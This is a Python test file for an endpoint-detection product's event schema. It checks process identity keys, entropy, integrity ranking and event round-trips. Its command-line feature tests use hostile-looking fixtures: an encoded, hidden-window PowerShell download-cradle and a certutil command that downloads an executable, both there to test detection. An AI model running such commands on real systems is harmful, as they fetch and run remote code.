#!/usr/bin/env python3
"""NYX normalized event model — identity, features, round-tripping.

The properties tested here are the ones every layer above depends on. In
particular ``process_key``: if process identity is wrong, the behavior graph
welds unrelated processes together and every correlation built on it is
confident nonsense. That is the most expensive kind of bug in an EDR, because
it produces plausible output.
"""

from __future__ import annotations

import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))

_FAILURES: list[str] = []


def _check(label: str, ok: bool) -> None:
    print(f"  [{'+' if ok else '!'}] {label}: {'PASS' if ok else 'FAIL'}")
    if not ok:
        _FAILURES.append(label)


def main() -> int:
    from valkyrie.nyx.schema import (
        CONF_INFERRED, EV_DNS_QUERY, EV_PROCESS_START, Event, ProcessRef,
        cmdline_features, integrity_rank, is_stable_key, process_key,
        shannon_entropy,
    )

    print("\n=== NYX schema ===\n")

    print("[1] Process identity survives PID reuse")
    a = process_key("h1", 4242, 1_700_000_000.4)
    b = process_key("h1", 4242, 1_700_000_900.9)
    _check("same PID at different start times → different keys", a != b)
    _check("sub-second jitter does not change the key",
           process_key("h1", 4242, 1_700_000_000.9) == a)
    _check("different hosts never collide",
           process_key("h2", 4242, 1_700_000_000.4) != a)
    _check("missing start time yields an unstable key",
           not is_stable_key(process_key("h1", 4242)))
    _check("a full key is stable", is_stable_key(a))

    print("\n[2] Command-line features (detection without the text)")
    enc = ("powershell -nop -w hidden -enc "
           "SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAATgBlAHQALgBXAGUAYgBDAGwAaQBl")
    f = cmdline_features(enc)
    _check("encoded flag detected", f["encoded_flag"] is True)
    _check("hidden-window flag detected", f["hidden_flag"] is True)
    _check("long base64 run measured", f["b64_run"] >= 40)
    plain = cmdline_features("notepad.exe C:/Users/dev/notes.txt")
    _check("benign command line sets no evasion flags",
           not plain["encoded_flag"] and not plain["hidden_flag"]
           and plain["b64_run"] == 0)
    _check("download hint detected",
           cmdline_features("certutil -urlcache -f http://x/y.exe y.exe")["download_hint"])
    _check("empty command line is safe, not an error",
           cmdline_features("")["length"] == 0)

    print("\n[3] Entropy")
    _check("random-looking text scores high", shannon_entropy("a8Fj29ZqPl03xYtR7wKm") > 3.5)
    _check("repetitive text scores low", shannon_entropy("aaaaaaaaaaaaaaaa") < 1.0)
    _check("empty string is 0.0, not a crash", shannon_entropy("") == 0.0)

    print("\n[4] Integrity ordering")
    _check("system outranks medium", integrity_rank("system") > integrity_rank("medium"))
    _check("unknown defaults to medium, never to low",
           integrity_rank("nonsense") == integrity_rank("medium"))

    print("\n[5] ProcessRef normalization")
    r = ProcessRef(pid=1, path="C:\\Windows\\System32\\CMD.EXE",
                   cmdline="cmd /c whoami").normalize()
    _check("name derived from path and lowercased", r.name == "cmd.exe")
    _check("features backfilled from cmdline", r.features.get("length", 0) > 0)
    _check("normalize is idempotent", r.normalize().name == "cmd.exe")

    print("\n[6] Event round-trip and derived fields")
    ev = Event(
        event_type=EV_PROCESS_START, ts=1_700_000_000.0, host="h1",
        actor=ProcessRef(pid=10, ppid=4, name="powershell.exe", start_ts=1_700_000_000.0,
                         user="dev"),
        parent=ProcessRef(pid=4, name="winword.exe", start_ts=1_699_999_000.0),
        target={"child": {"pid": 11, "name": "cmd.exe"}},
        confidence=CONF_INFERRED, source="test",
    )
    back = Event.from_dict(ev.to_dict())
    _check("round-trip preserves type and host",
           back.event_type == ev.event_type and back.host == ev.host)
    _check("round-trip preserves actor identity", back.pkey == ev.pkey)
    _check("round-trip preserves parent identity", back.parent_pkey == ev.parent_pkey)
    _check("round-trip preserves collector confidence", back.confidence == CONF_INFERRED)
    _check("user backfilled from actor", ev.user == "dev")

    print("\n[7] target_str lookup")
    dns = Event(event_type=EV_DNS_QUERY, target={"domain": "example.com"})
    _check("first non-empty key wins", dns.target_str("ip", "domain") == "example.com")
    _check("all-missing yields empty string, not None",
           dns.target_str("nope") == "")

    print("\n" + "=" * 52)
    if _FAILURES:
        print(f"FAILED: {len(_FAILURES)} check(s)")
        for f in _FAILURES:
            print(f"  - {f}")
        return 1
    print("All checks PASSED.")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
